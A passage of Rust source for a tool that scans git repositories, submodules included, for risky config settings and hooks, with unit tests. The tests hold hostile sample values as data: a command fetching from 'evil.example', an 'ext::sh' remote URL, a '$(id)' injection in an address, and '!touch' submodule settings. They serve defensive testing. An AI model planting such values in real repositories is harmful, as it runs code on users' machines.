        settings = without_repeated_submodule_addresses(settings, &shared_modules(&paths.common_dir, &scanned));
        let main_checkout_fingerprint = if untrustable.is_some() {
            None
        } else {
            main_checkout_fingerprint(&paths, &settings, &hooks, &scanned, hooks_truncated)
        };
        for sub in &scanned {
            settings.extend(sub.settings.iter().cloned());
            hooks.extend(sub.hooks.iter().cloned());
        }
        Ok(GitTrustScan {
            local_remotes: local_remotes(&settings),
            items: trust_items(&settings, &hooks),
            hooks_truncated,
            untrustable,
            hooks_path: dir.to_string_lossy().into_owned(),
            submodules: submodules.len(),
            gitlinks: find.gitlinks,
            fingerprint: fingerprint(&settings, &hooks, hooks_truncated),
            older_fingerprints: older_fingerprints(&all, &scanned, &hooks, hooks_truncated),
            main_checkout_fingerprint,
            submodule_only_filters: submodule_only_filters.into_iter().collect(),
            parts: ScanParts {
                settings,
                hooks,
                hooks_truncated,
            },
        })
    }

    /// Every submodule git folder: those under the common git folder's
    /// `modules/` and, in a linked worktree, under the worktree's own,
    /// nested ones included, whether or not the index names them; and the
    /// git folder of every gitlink in the index, followed through a `.git`
    /// file, and through each submodule's own index for nested ones. A gitlink whose checkout
    /// has no `.git` is not checked out, so git runs nothing there. Any
    /// git folder that cannot be found or read, or that lies outside the
    /// repository's git folder and work tree, and any cap that is reached,
    /// sets [`SubmoduleFind::problem`]: the scan is then not one to trust.
    fn submodule_git_dirs(&self, paths: &WritePaths) -> Result<SubmoduleFind, String> {
        let mut find = SubmoduleFind::default();
        let mut seen: std::collections::BTreeMap<PathBuf, usize> = Default::default();
        let roots: Vec<PathBuf> = [&paths.common_dir, &paths.top]
            .iter()
            .filter_map(|p| std::fs::canonicalize(p).ok())
            .collect();
        collect_module_dirs(&paths.common_dir.join("modules"), "", 0, &mut find);
        // A linked worktree keeps the folders of its own submodules here. A
        // switch to a branch without the submodule leaves both this folder
        // and the checkout, and a switch back uses them again.
        let same = |a: &Path, b: &Path| matches!((std::fs::canonicalize(a), std::fs::canonicalize(b)), (Ok(a), Ok(b)) if a == b);
        if !same(&paths.git_dir, &paths.common_dir) {
            collect_module_dirs(&paths.git_dir.join("modules"), "", 0, &mut find);
        }
        // By canonical path, with each folder's place in `find.dirs`.
        for dir in std::mem::take(&mut find.dirs) {
            match std::fs::canonicalize(&dir.git_dir) {
                Ok(canonical) => {
                    if let std::collections::btree_map::Entry::Vacant(slot) = seen.entry(canonical) {
                        slot.insert(find.dirs.len());
                        find.dirs.push(dir);
                    }
                }
                Err(e) => find.fail(format!("Automatic could not read {}: {e}", dir.git_dir.display())),
            }
        }
        // Gitlinks, from the repository's index, then each submodule's.
        let mut queue: Vec<(PathBuf, Option<PathBuf>, String, usize)> =
            vec![(paths.top.clone(), None, String::new(), 0)];
        while let Some((work_tree, git_dir, prefix, depth)) = queue.pop() {
            let listed = match self.gitlinks(&work_tree, git_dir.as_deref()) {
                Ok(listed) => listed,
                Err(e) => {
                    find.fail(format!(
                        "Automatic could not list the submodules in {}: {e}",
                        work_tree.display()
                    ));
                    continue;
                }
            };
            for path in listed {
                find.gitlinks += 1;
                let label = if prefix.is_empty() {
                    path.clone()
                } else {
                    format!("{prefix}/{path}")
                };
                let checkout = path
                    .split('/')
                    .fold(work_tree.clone(), |acc, part| acc.join(part));
                let resolved = match resolve_dot_git(&checkout.join(".git"), &roots) {
                    Ok(Some(dir)) => dir,
                    Ok(None) => continue,
                    Err(e) => {
                        find.fail(format!("The submodule {label}: {e}"));
                        continue;
                    }
                };
                // Ask git too. Any disagreement, or a refusal, fails closed.
                match self.git_dir_of(&checkout) {
                    Ok(by_git) if by_git == resolved => {}
                    Ok(by_git) => {
                        find.fail(format!(
                            "The submodule {label}: git uses the git folder {}, not {}",
                            by_git.display(),
                            resolved.display()
                        ));
                        continue;
                    }
                    Err(e) => {
                        find.fail(format!(
                            "The submodule {label}: git could not read its git folder: {e}"
                        ));
                        continue;
                    }
                }
                if depth + 1 >= MAX_SUBMODULE_DEPTH {
                    find.fail(format!(
                        "The submodule {label} is nested deeper than Automatic checks"
                    ));
                    continue;
                }
                let index = *seen.entry(resolved.clone()).or_insert(find.dirs.len());
                if index == find.dirs.len() {
                    find.dirs.push(SubmoduleDir {
                        label: label.clone(),
                        git_dir: resolved.clone(),
                        checkout: None,
                    });
                }
                find.dirs[index].checkout.get_or_insert_with(|| checkout.clone());
                queue.push((checkout, Some(resolved), label, depth + 1));
            }
            if find.dirs.len() > MAX_SUBMODULES || find.gitlinks > MAX_SUBMODULES * 4 {
                find.fail(format!("This repository has more than {MAX_SUBMODULES} submodules, more than Automatic checks"));
                break;
            }
        }
        find.dirs.truncate(MAX_SUBMODULES);
        Ok(find)
    }

    /// The gitlink paths (mode 160000) in the index of the work tree
    /// `work_tree`, whose git folder is `git_dir` (`None` for this
    /// repository). Only the index is read.
    fn gitlinks(&self, work_tree: &Path, git_dir: Option<&Path>) -> Result<Vec<String>, String> {
        let mut args: Vec<String> = Vec::new();
        if let Some(git_dir) = git_dir {
            let (Some(g), Some(w)) = (git_dir.to_str(), work_tree.to_str()) else {
                return Err("its folder has a name Automatic cannot read".into());
            };
            args.push(format!("--git-dir={g}"));
            args.push(format!("--work-tree={w}"));
        }
        args.extend(["ls-files", "-s", "-z", "--full-name"].map(String::from));
        let refs: Vec<&str> = args.iter().map(String::as_str).collect();
        let listed = self.output(&refs, "ls-files")?;
        listed
            .split(|b| *b == 0)
            .filter(|r| r.starts_with(b"160000 "))
            .filter_map(|r| r.iter().position(|b| *b == b'\t').map(|tab| &r[tab + 1..]))
            .map(|path| {
                std::str::from_utf8(path)
                    .map(str::to_string)
                    .map_err(|_| "a submodule path is not valid UTF-8".to_string())
            })
            .collect()
    }

    /// The git folder git itself uses for the checkout `checkout`,
    /// canonical, from `git rev-parse --absolute-git-dir` run there through
    /// the isolated read builder.
    fn git_dir_of(&self, checkout: &Path) -> Result<PathBuf, String> {
        let dir = checkout
            .to_str()
            .ok_or("its folder has a name Automatic cannot read")?;
        let out = self.output(&["-C", dir, "rev-parse", "--absolute-git-dir"], "rev-parse")?;
        let text = String::from_utf8_lossy(&out);
        let path = text.trim_end_matches(['\n', '\r']);
        if path.is_empty() || path.contains('\n') {
            return Err("git printed no single git folder".into());
        }
        std::fs::canonicalize(path).map_err(|e| format!("{path} cannot be found: {e}"))
    }

    /// One submodule's risky settings, read in the submodule's own context
    /// (its config and its worktree config, as git inside the submodule
    /// reads them), and its hooks. A submodule config that includes another
    /// file (`include.path` or `includeIf.<condition>.path`) cannot be
    /// trusted: whether an `includeIf` applies depends on where and how git
    /// runs, so the scan cannot promise to see what git will.
    fn scan_submodule(&self, sub: &SubmoduleDir) -> Result<SubmoduleScan, String> {
        let scope = format!("{SUBMODULE_SCOPE}{}", sub.label);
        let refuse = |why: String| -> Result<SubmoduleScan, String> {
            Ok((Vec::new(), Vec::new(), Some(format!("{why}, so git actions cannot run here. Use a terminal for git in this repository."))))
        };
        let Some(git_dir) = sub.git_dir.to_str() else {
            return refuse(format!(
                "The submodule folder {} has a name Automatic cannot read",
                sub.git_dir.display()
            ));
        };
        // git then takes hooks from the folder it names, which the scan does
        // not list. git writes one only for a linked worktree.
        match std::fs::symlink_metadata(sub.git_dir.join("commondir")) {
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            _ => {
                return refuse(format!(
                    "The git folder of the submodule {} has a commondir file, which makes git use another folder's hooks",
                    sub.label
                ))
            }
        }
        let git_dir_arg = format!("--git-dir={git_dir}");
        // git enters the folder `core.worktree` names before it reads config,
        // and fails when that is gone, as after `git submodule deinit` or a
        // switch to a branch without the submodule. Any folder that exists
        // will do: the settings read are the same.
        let work_tree_arg = format!("--work-tree={git_dir}");
        // Includes are refused below, so reading without them is complete.
        let read = |pattern: &str| -> Result<Vec<ScopedSetting>, String> {
            let out = self.output_allowing(
                &[
                    &git_dir_arg,
                    &work_tree_arg,
                    "config",
                    "--show-scope",
                    "--no-includes",
                    "-z",
                    "--get-regexp",
                    pattern,
                ],
                "config",
                Some(1),
            )?;
            Ok(parse_scoped_settings(&out)
                .into_iter()
                .filter(|s| s.scope == "local" || s.scope == "worktree")
                .map(|s| ScopedSetting {
                    scope: scope.clone(),
                    ..s
                })
                .collect())
        };
        let includes = read(r"^(include\.path|includeif\..*\.path)$")?;
        if let Some(found) = includes.first() {
            return refuse(format!(
                "The submodule {} includes other config files ({} = {}), which Automatic cannot check",
                sub.label, found.key, found.value
            ));
        }
        let settings = read(".")?;
        let hooks_path = settings
            .iter()
            .rev()
            .find(|s| s.key == "core.hookspath")
            .map(|s| s.value.clone());
        let worktree = read(r"^core\.worktree$")?
            .pop()
            .map(|s| s.value)
            .unwrap_or_default();
        let work_tree = if worktree.is_empty() {
            sub.git_dir
                .parent()
                .map(Path::to_path_buf)
                .unwrap_or_else(|| sub.git_dir.clone())
        } else {
            sub.git_dir.join(worktree)
        };
        let dir = hooks_dir(hooks_path.as_deref(), &work_tree, &sub.git_dir);
        let (mut hooks, reason) = list_hooks(&dir)?;
        for hook in &mut hooks {
            hook.submodule = Some(sub.label.clone());
        }
        Ok((settings, hooks, reason))
    }
}

/// All of one submodule's settings, its hooks, and why it cannot be
/// trusted, if it cannot.
type SubmoduleScan = (Vec<ScopedSetting>, Vec<HookFile>, Option<String>);

/// A submodule's git folder, and how it is named to the user.
#[derive(Debug, Clone)]
struct SubmoduleDir {
    /// Its name for a folder found under a `modules/` folder, or its path
    /// from the top of the repository for one only the index led to.
    label: String,
    git_dir: PathBuf,
    /// Where the index has it checked out. `None` when the checked-out
    /// branch has no such submodule, or it is not checked out.
    checkout: Option<PathBuf>,
}

/// What [`GitRepo::submodule_git_dirs`] found.
#[derive(Debug, Default)]
struct SubmoduleFind {
    dirs: Vec<SubmoduleDir>,
    /// Gitlinks in the indexes read, checked out or not.
    gitlinks: usize,
    /// Why the submodules could not all be checked.
    problem: Option<String>,
}

impl SubmoduleFind {
    fn fail(&mut self, reason: String) {
        self.problem.get_or_insert_with(|| {
            format!("{reason}, so git actions cannot run here. Use a terminal for git in this repository.")
        });
    }
}

/// One submodule git folder the scan read, and what it found there.
struct ScannedSubmodule {
    dir: SubmoduleDir,
    /// The settings the fingerprint covers ([`fingerprinted`]).
    settings: Vec<ScopedSetting>,
    /// Every setting, for the older forms' rules.
    all_settings: Vec<ScopedSetting>,
    hooks: Vec<HookFile>,
}

/// The settings of each scanned submodule folder under `common_dir`'s
/// `modules/`, by submodule name: git keeps the submodule `<name>` at
/// `modules/<name>`, wherever it is checked out. A worktree's own submodule
/// folders are left out, so the main checkout and its worktrees get the
/// same answer.
fn shared_modules<'a>(
    common_dir: &Path,
    submodules: &'a [ScannedSubmodule],
) -> std::collections::BTreeMap<String, &'a [ScopedSetting]> {
    // A folder that cannot be resolved matches nothing, so its address
    // stays in the fingerprint.
    let Ok(root) = std::fs::canonicalize(common_dir.join("modules")) else {
        return Default::default();
    };
    submodules
        .iter()
        .filter_map(|sub| {
            let dir = std::fs::canonicalize(&sub.dir.git_dir).ok()?;
            let parts: Option<Vec<&str>> = dir.strip_prefix(&root).ok()?.iter().map(|part| part.to_str()).collect();
            Some((parts?.join("/"), sub.settings.as_slice()))
        })
        .collect()
}

/// [`GitTrustScan::main_checkout_fingerprint`] for a scan at `paths`.
/// `settings` and `hooks` are the repository's own, `submodules` every
/// submodule folder the scan read. `None` outside a linked worktree, when
/// the worktree has no submodule git folder of its own (its fingerprint is
/// then already the main checkout's), or when one of those folders adds
/// anything its twin in the common git folder lacks.
fn main_checkout_fingerprint(
    paths: &WritePaths,
    settings: &[ScopedSetting],
    hooks: &[HookFile],
    submodules: &[ScannedSubmodule],
    hooks_truncated: bool,
) -> Option<String> {
    let canonical = |p: &Path| std::fs::canonicalize(p).ok();
    let git_dir = canonical(&paths.git_dir)?;
    let common_dir = canonical(&paths.common_dir)?;
    if git_dir == common_dir {
        return None;
    }
    let own_root = git_dir.join("modules");
    let shared_root = common_dir.join("modules");
    let mut kept_settings = settings.to_vec();
    let mut kept_hooks = hooks.to_vec();
    let mut shared: Vec<(PathBuf, &ScannedSubmodule)> = Vec::new();
    let mut own: Vec<(PathBuf, &ScannedSubmodule)> = Vec::new();
    for sub in submodules {
        let dir = canonical(&sub.dir.git_dir)?;
        if let Ok(rel) = dir.strip_prefix(&own_root) {
            own.push((rel.to_path_buf(), sub));
            continue;
        }
        if let Ok(rel) = dir.strip_prefix(&shared_root) {
            shared.push((rel.to_path_buf(), sub));
        }
        kept_settings.extend(sub.settings.iter().cloned());
        kept_hooks.extend(sub.hooks.iter().cloned());
    }
    if own.is_empty() {
        return None;
    }
    for (rel, sub) in &own {
        let (_, twin) = shared.iter().find(|(r, _)| r == rel)?;
        let mut worktree_values: Vec<&str> = Vec::new();
        for s in &sub.settings {
            if s.key == "core.worktree" {
                worktree_values.push(&s.value);
            } else if !twin.settings.iter().any(|t| t.key == s.key && t.value == s.value) {
                return None;
            }
        }
        // Its work tree must be this worktree's checkout of the submodule.
        // When the index has none, it must be a folder in this worktree, or
        // unset, as `git switch --recurse-submodules` leaves it.
        let ours = match (worktree_values.as_slice(), &sub.dir.checkout) {
            ([value], Some(checkout)) => canonical(&sub.dir.git_dir.join(value))? == canonical(checkout)?,
            ([value], None) => names_a_folder_inside(&canonical(&sub.dir.git_dir)?, value, &canonical(&paths.top)?),
            ([], None) => true,
            _ => false,
        };
        if !ours {
            return None;
        }
        if !sub
            .hooks
            .iter()
            .all(|h| twin.hooks.iter().any(|t| t.name == h.name && t.digest == h.digest))
        {
            return None;
        }
    }
    Some(fingerprint(&kept_settings, &kept_hooks, hooks_truncated))
}

/// The git folder a submodule checkout's `.git` names, canonical. `None`
/// when there is no `.git`: the submodule is not checked out. A `.git`
/// file is followed through its `gitdir:` line, relative to the file. The
/// folder must hold `HEAD` and lie inside one of `roots` (the repository's
/// git folder and work tree), or it is refused.
pub(crate) fn resolve_dot_git(
    dot_git: &Path,
    roots: &[PathBuf],
) -> Result<Option<PathBuf>, String> {
    let meta = match std::fs::symlink_metadata(dot_git) {
        Ok(meta) => meta,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(format!("could not read {}: {e}", dot_git.display())),
    };
    let target = if meta.is_dir() {
        dot_git.to_path_buf()
    } else if meta.is_file() {
        if meta.len() > 4096 {
            return Err(format!(
                "{} is too large to be a git file",
                dot_git.display()
            ));
        }
        let text = std::fs::read_to_string(dot_git)
            .map_err(|e| format!("could not read {}: {e}", dot_git.display()))?;
        let named = parse_git_file(&text).ok_or_else(|| {
            format!(
                "{} is not a git file git would read the same way",
                dot_git.display()
            )
        })?;
        let named = PathBuf::from(named);
        if named.is_absolute() {
            named
        } else {
            dot_git.parent().map(|p| p.join(&named)).unwrap_or(named)
        }
    } else {
        return Err(format!(
            "{} is neither a folder nor a git file",
            dot_git.display()
        ));
    };
    let canonical = std::fs::canonicalize(&target)
        .map_err(|e| format!("its git folder {} cannot be found: {e}", target.display()))?;
    if !roots.iter().any(|root| canonical.starts_with(root)) {
        return Err(format!(
            "its git folder {} is outside this repository",
            canonical.display()
        ));
    }
    if !canonical.join("HEAD").is_file() {
        return Err(format!("{} is not a git folder", canonical.display()));
    }
    Ok(Some(canonical))
}

/// The path in a `.git` file, read as git reads it (`read_gitfile_gently`):
/// the content must start with `gitdir: `, and the path is the rest with
/// only trailing line feeds and carriage returns removed. `None` for
/// anything else, including a path that still holds a line break (a junk
/// line) or is empty. Leading spaces stay part of the path, as in git.
pub(crate) fn parse_git_file(text: &str) -> Option<&str> {
    let rest = text.strip_prefix("gitdir: ")?;
    let path = rest.trim_end_matches(['\n', '\r']);
    (!path.is_empty() && !path.contains(['\n', '\r', '\0'])).then_some(path)
}

/// Add the git folders under `modules`, a `modules/` folder of git, to
/// `find`: each child with a `HEAD` is one, and may hold a `modules/` of its
/// own. `prefix` names the parents for the label. Fails closed, through
/// [`SubmoduleFind::fail`]: a folder that cannot be listed, a `HEAD` that is
/// not a file Automatic can read (git accepts one that is a dangling
/// symlink), and a cap that stops the walk. A missing `modules` holds none.
fn collect_module_dirs(modules: &Path, prefix: &str, depth: usize, find: &mut SubmoduleFind) {
    let entries = match std::fs::read_dir(modules).and_then(|entries| entries.collect::<Result<Vec<_>, _>>()) {
        Ok(entries) => entries,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return,
        Err(e) => {
            find.fail(format!("Automatic could not list the submodule folder {}: {e}", modules.display()));
            return;
        }
    };
    let mut dirs: Vec<PathBuf> = Vec::new();
    for path in entries.into_iter().map(|e| e.path()) {
        match std::fs::metadata(&path) {
            Ok(meta) if meta.is_dir() => dirs.push(path),
            // A plain file, such as `.DS_Store`, is no submodule.
            Ok(_) => {}
            Err(e) => find.fail(format!("Automatic could not read {}: {e}", path.display())),
        }
    }
    if dirs.is_empty() {
        return;
    }
    if depth >= MAX_SUBMODULE_DEPTH || find.dirs.len() > MAX_SUBMODULES {
        find.fail(format!(
            "This repository's submodules go deeper than {MAX_SUBMODULE_DEPTH} levels or number more than \
             {MAX_SUBMODULES}, more than Automatic checks"
        ));
        return;
    }
    dirs.sort();
    for dir in dirs {
        let name = dir
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        let label = if prefix.is_empty() {
            name
        } else {
            format!("{prefix}/{name}")
        };
        match has_head(&dir) {
            Ok(true) => {
                find.dirs.push(SubmoduleDir {
                    label: label.clone(),
                    git_dir: dir.clone(),
                    checkout: None,
                });
                collect_module_dirs(&dir.join("modules"), &label, depth + 1, find);
            }
            // A submodule named `a/b` keeps its folder at `modules/a/b`.
            Ok(false) => collect_module_dirs(&dir, &label, depth + 1, find),
            Err(e) => find.fail(format!("Automatic could not read {}: {e}", dir.join("HEAD").display())),
        }
    }
}

/// Whether the folder `dir` holds a `HEAD`, which makes it a git folder. An
/// error when it holds one that is not a file Automatic can read. A real
/// folder called `HEAD` does not count, as in git: where the file system
/// ignores case, it is the submodule `a/head` in `modules/a`.
fn has_head(dir: &Path) -> std::io::Result<bool> {
    let head = dir.join("HEAD");
    match std::fs::symlink_metadata(&head) {
        Ok(meta) if meta.is_dir() => return Ok(false),
        Ok(_) => {}
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(false),
        Err(e) => return Err(e),
    }
    if !std::fs::metadata(&head)?.is_file() {
        return Err(std::io::Error::other("it is not a file"));
    }
    std::fs::File::open(&head).map(|_| true)
}

/// Whether `value`, the `core.worktree` of the submodule git folder
/// `git_dir`, names a folder inside `top`, which need not exist. Both are
/// canonical. Each symlink is followed before the next part, so a `..`
/// after one leaves the folder it points to, as in the file system. One
/// that cannot be followed is refused.
fn names_a_folder_inside(git_dir: &Path, value: &str, top: &Path) -> bool {
    let mut path = PathBuf::new();
    for part in git_dir.join(value).components() {
        match part {
            std::path::Component::CurDir => {}
            std::path::Component::ParentDir => {
                path.pop();
            }
            other => path.push(other),
        }
        if std::fs::symlink_metadata(&path).is_ok_and(|meta| meta.is_symlink()) {
            match std::fs::canonicalize(&path) {
                Ok(real) => path = real,
                Err(_) => return false,
            }
        }
    }
    path != top && path.starts_with(top)
}

/// The driver name in a `filter.<name>.<variable>` key.
fn filter_name(key: &str) -> Option<String> {
    let rest = key.strip_prefix("filter.")?;
    let (name, _) = rest.rsplit_once('.')?;
    Some(name.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn setting(scope: &str, key: &str, value: &str) -> ScopedSetting {
        ScopedSetting {
            scope: scope.into(),
            key: key.into(),
            value: value.into(),
        }
    }

    #[test]
    fn scoped_settings_parse_with_and_without_values() {
        let out = b"local\0core.sshcommand\nssh -i x\0global\0credential.helper\nosxkeychain\0local\0core.fsmonitor\0";
        assert_eq!(
            parse_scoped_settings(out),
            [
                setting("local", "core.sshcommand", "ssh -i x"),
                setting("global", "credential.helper", "osxkeychain"),
                setting("local", "core.fsmonitor", ""),
            ]
        );
    }

    #[test]
    fn only_repository_settings_count() {
        let settings = [
            setting("global", "credential.helper", "osxkeychain"),
            setting("command", "core.sshcommand", "false"),
            setting("local", "core.hookspath", "hooks"),
        ];
        let items = trust_items(&settings, &[]);
        assert_eq!(items.len(), 1);
        assert_eq!(items[0].name, "core.hookspath");
        // The user's own settings do not change the fingerprint.
        assert_eq!(
            fingerprint(&settings, &[], false),
            fingerprint(&settings[2..], &[], false)
        );
    }

    #[test]
    fn the_fingerprint_follows_values_and_hooks_not_order() {
        let a = setting("local", "core.sshcommand", "ssh");
        let b = setting("local", "filter.x.clean", "cat");
        let hook = HookFile {
            name: "pre-commit".into(),
            path: "/r/.git/hooks/pre-commit".into(),
            digest: "1".into(),
            submodule: None,
        };
        let base = fingerprint(&[a.clone(), b.clone()], std::slice::from_ref(&hook), false);
        assert_eq!(
            base,
            fingerprint(&[b.clone(), a.clone()], std::slice::from_ref(&hook), false)
        );
        assert_ne!(base, fingerprint(&[a.clone(), b.clone()], &[], false));
        assert_ne!(
            base,
            fingerprint(
                &[a.clone(), b.clone()],
                &[HookFile {
                    digest: "2".into(),
                    ..hook.clone()
                }],
                false
            )
        );
        assert_ne!(
            base,
            fingerprint(
                &[a.clone(), setting("local", "filter.x.clean", "sh")],
                std::slice::from_ref(&hook),
                false
            )
        );
        assert_ne!(base, fingerprint(&[a, b], &[hook], true));
    }

    #[test]
    fn commands_are_shown_in_full_and_only_address_passwords_are_masked() {
        // Settings git runs are never changed, even when they look like an
        // address with a user part.
        let command = "sh -c '$(curl https://evil.example/x)@host'";
        for key in [
            "core.sshcommand",
            "core.fsmonitor",
            "credential.helper",
            "filter.x.clean",
            "core.gitproxy",
            "remote.origin.uploadpack",
        ] {
            assert_eq!(shown_value(key, command), command, "{}", key);
            assert_eq!(
                shown_value(key, "https://me:tok@host/x"),
                "https://me:tok@host/x",
                "{}",
                key
            );
        }
        // Address settings mask the password and keep the user name.
        assert_eq!(
            shown_value("remote.origin.url", "https://me:tok@github.com/o/r.git"),
            "https://me:***@github.com/o/r.git"
        );
        assert_eq!(
            shown_value("http.proxy", "http://u:p@proxy:8080"),
            "http://u:***@proxy:8080"
        );
        assert_eq!(
            shown_value("url.https://x/.insteadof", "https://a:b@y/"),
            "https://a:***@y/"
        );
        // A value that is not a plain address, or whose user part holds
        // shell characters, shows as it is.
        for raw in [
            "ext::sh -c touch% /tmp/pwned",
            "https://$(id):x@host/",
            "https://a b:c@host/",
            "https://me@host/",
            "git@github.com:o/r",
            "https://u:p@ho st/",
        ] {
            assert_eq!(shown_value("remote.origin.url", raw), raw);
        }
        // Keys are never changed.
        let items = trust_items(
            &[setting("local", "url.https://me:tok@host/.insteadof", "x")],
            &[],
        );
        assert_eq!(items[0].name, "url.https://me:tok@host/.insteadof");
    }

    #[test]
    fn every_older_form_but_the_first_is_carried_over() {
        // Raising the form without carrying the last one over would ask
        // every user to trust every folder again.
        assert_eq!(CARRIED_FORMS.to_vec(), (2..FINGERPRINT_FORM).collect::<Vec<_>>());
    }

    #[test]
    fn each_forms_fingerprint_matches_its_pinned_digest() {
        // Saved trust records hold these. When a digest changes, the rules
        // changed: raise the form and carry the old one over. Never edit a
        // digest here.
        let own = [
            setting("local", "core.bare", "false"),
            setting("local", "remote.origin.url", "https://h/a"),
            setting("local", "branch.s.automaticbase", "main"),
            setting("local", "submodule.lib.active", "true"),
            setting("local", "submodule.lib.url", "https://h/lib"),
        ];
        let sub_all = vec![
            setting("submodule lib", "remote.origin.url", "https://h/lib"),
            setting("submodule lib", "branch.m.vscode-merge-base", "x"),
        ];
        let hook = |name: &str, path: &str, digest: &str, submodule: Option<&str>| HookFile {
            name: name.into(),
            path: path.into(),
            digest: digest.into(),
            submodule: submodule.map(str::to_string),
        };
        let hooks = [
            hook("pre-commit", "/r/.git/hooks/pre-commit", "abc", None),
            hook("pre-push", "/r/.git/modules/lib/hooks/pre-push", "def", Some("lib")),
        ];
        let scanned = ScannedSubmodule {
            dir: SubmoduleDir {
                label: "lib".into(),
                git_dir: PathBuf::from("/r/.git/modules/lib"),
                checkout: None,
            },
            settings: fingerprinted(sub_all.clone()),
            all_settings: sub_all,
            hooks: Vec::new(),
        };
        let shared = [("lib".to_string(), scanned.settings.as_slice())].into();
        let mut current = without_repeated_submodule_addresses(fingerprinted(own.to_vec()), &shared);
        current.extend(scanned.settings.iter().cloned());
        let current = fingerprint(&current, &hooks, false);
        let older = older_fingerprints(&own, std::slice::from_ref(&scanned), &hooks, false);
        assert_eq!(older[&2], "36a3ba69b69e48d8900650c25d16ac30101869ad5017cab74eed500ad1cd9036");
        assert_eq!(older[&3], "f57461557cb8b6fe8d115334c1e367d08544b29f32bb0702556f7b4ede9d7660");
        assert_eq!(current, "57b03eb168e6bd555013dadee43a8715a369d550c16c3405d4efb47eb33c6f58");
    }

    #[test]
    fn a_submodules_on_off_setting_needs_no_trust() {
        let none = Default::default();
        for value in ["true", "false"] {
            assert!(needs_no_trust("submodule.a.b.active", value, &none), "{value}");
        }
        for (key, value) in [
            ("submodule.lib.active", ""),
            ("submodule.lib.active", "!touch /tmp/x"),
            ("submodule.active", "true"),
            ("submodule.lib.update", "!touch /tmp/x"),
            ("submodule.lib.url", "https://example.com/lib"),
            ("submodule.recurse", "true"),
        ] {
            assert!(!needs_no_trust(key, value, &none), "{key}={value}");
        }
    }

    #[test]
    fn only_a_submodule_address_that_repeats_its_git_folders_is_left_out() {
        let remote = |name: &str, url: &str| setting("submodule x", &format!("remote.{name}.url"), url);
        let same = [remote("origin", "https://h/a")];
        let two = [remote("origin", "https://h/a"), remote("origin", "https://h/b")];
        let fork = [remote("origin", "https://h/a"), remote("fork", "https://h/b")];
        let renamed = [remote("upstream", "https://h/a"), setting("submodule x", "remote.upstream.pushurl", "https://h/p")];
        let unclear = [remote("upstream", "https://h/a"), remote("fork", "https://h/b")];
        let modules: std::collections::BTreeMap<String, &[ScopedSetting]> = [
            ("a.b/c".to_string(), &same[..]),
            ("two".to_string(), &two[..]),
            ("fork".to_string(), &fork[..]),
            ("renamed".to_string(), &renamed[..]),
            ("unclear".to_string(), &unclear[..]),
            ("none".to_string(), &[]),
        ]
        .into();
        let url = |name: &str, value: &str| setting("local", &format!("submodule.{name}.url"), value);
        let repeated = vec![url("a.b/c", "https://h/a"), url("renamed", "https://h/a"), url("fork", "https://h/a")];
        assert!(without_repeated_submodule_addresses(repeated, &modules).is_empty());
        let kept = vec![
            url("a.b/c", "https://h/b"),
            url("two", "https://h/a"),
            url("fork", "https://h/b"),
            url("unclear", "https://h/a"),
            url("none", "https://h/a"),
            url("uncloned", "https://h/a"),
            setting("local", "submodule.a.b/c.update", "https://h/a"),
            setting("local", "remote.origin.url", "https://h/a"),
        ];
        assert_eq!(without_repeated_submodule_addresses(kept.clone(), &modules), kept);
        // git uses the last of two addresses, so neither is left out.
        for second in [
            setting("local", "submodule.a.b/c.url", "https://h/a"),
            setting("worktree", "submodule.a.b/c.url", "https://h/a"),
        ] {
            let both = vec![url("a.b/c", "https://h/b"), second];
            assert_eq!(without_repeated_submodule_addresses(both.clone(), &modules), both);
        }
    }

    #[test]
    fn a_folder_called_head_is_no_git_folder() {
        let dir = tempfile::tempdir().unwrap();
        // `modules/libs/head`, as a file system that ignores case shows it.
        let module = dir.path().join("libs").join("HEAD");
        std::fs::create_dir_all(&module).unwrap();
        std::fs::write(module.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        let mut find = SubmoduleFind::default();
        collect_module_dirs(dir.path(), "", 0, &mut find);
        assert_eq!(find.problem, None);
        let labels: Vec<&str> = find.dirs.iter().map(|d| d.label.as_str()).collect();
        assert_eq!(labels, ["libs/HEAD"]);
    }

    #[cfg(unix)]
    #[test]
    fn a_work_tree_path_is_followed_as_the_file_system_does() {
        let dir = tempfile::tempdir().unwrap();
        let base = std::fs::canonicalize(dir.path()).unwrap();
        let (git_dir, top, outside) = (base.join("g"), base.join("top"), base.join("outside").join("deep"));
        for folder in [&git_dir, &top.join("lib"), &outside] {
            std::fs::create_dir_all(folder).unwrap();
        }
        std::os::unix::fs::symlink(&outside, top.join("link")).unwrap();
        std::os::unix::fs::symlink(top.join("lib"), top.join("inner")).unwrap();
        std::os::unix::fs::symlink("nowhere", top.join("dangling")).unwrap();
        for inside in ["../top/lib", "../top/gone", "../top/gone/deeper", "../top/inner", "../top/lib/../gone"] {
            assert!(names_a_folder_inside(&git_dir, inside, &top), "{inside}");
        }
        for bad in ["../top", "../outside", "../top/link", "../top/link/../evil", "../top/link/new", "../top/dangling", "../top-2"] {
            assert!(!names_a_folder_inside(&git_dir, bad, &top), "{bad}");
        }
    }

    #[test]
    fn git_files_are_read_exactly_as_git_reads_them() {
        assert_eq!(
            parse_git_file("gitdir: ../.git/modules/a\n"),
            Some("../.git/modules/a")
        );
        assert_eq!(parse_git_file("gitdir: x\r\n\n"), Some("x"));
        // Leading spaces belong to the path, as in git.
        assert_eq!(parse_git_file("gitdir:   x\n"), Some("  x"));
        for bad in [
            "junk\ngitdir: x\n",
            "gitdir: x\njunk\n",
            "gitdir:x\n",
            " gitdir: x",
            "gitdir: \n",
            "GITDIR: x",
        ] {
            assert_eq!(parse_git_file(bad), None, "{:?}", bad);
        }
    }

    #[test]
    fn submodule_settings_count_and_name_their_submodule() {
        let settings = vec![
            setting("submodule lib/sub", "core.fsmonitor", "touch /tmp/x"),
            setting("submodule lib/sub", "filter.s.clean", "cat"),
        ];
        assert_eq!(settings.len(), 2);
        let items = trust_items(&settings, &[]);
        assert_eq!(items[0].submodule.as_deref(), Some("lib/sub"));
        assert_ne!(
            fingerprint(&settings, &[], false),
            fingerprint(&[], &[], false)
        );
        assert_eq!(filter_name("filter.a.b.clean").as_deref(), Some("a.b"));
    }

    #[test]
    fn hooks_path_is_from_the_top_when_relative() {
